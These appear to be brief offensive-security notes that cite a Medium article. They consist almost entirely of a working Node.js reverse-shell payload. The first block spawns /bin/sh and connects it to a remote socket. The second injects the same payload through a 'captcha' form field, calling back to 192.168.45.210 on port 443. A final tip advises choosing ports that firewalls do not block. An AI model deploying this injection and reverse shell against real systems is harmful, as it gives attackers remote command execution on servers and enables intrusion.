
https://medium.com/dont-code-me-on-that/bunch-of-shells-nodejs-cdd6eb740f73


```
(function(){ var net = require("net"), cp = require("child_process"), sh = cp.spawn("/bin/sh", []); var client = new net.Socket(); client.connect(12345, "127.0.0.1", function(){ client.pipe(sh.stdin); sh.stdout.pipe(client); sh.stderr.pipe(client); }); return /a/;})();
```

**Example
```
full_name=admin&address=admin&card=2323e24&cvc=213214&date=214215&captcha=3;(function(){ var net = require("net"), cp = require("child_process"), sh = cp.spawn("/bin/sh", []); var client = new net.Socket(); client.connect(443, "192.168.45.210", function(){ client.pipe(sh.stdin); sh.stdout.pipe(client); sh.stderr.pipe(client); }); return /a/;})();
```

**Also look out for which port to use/that are not blocked
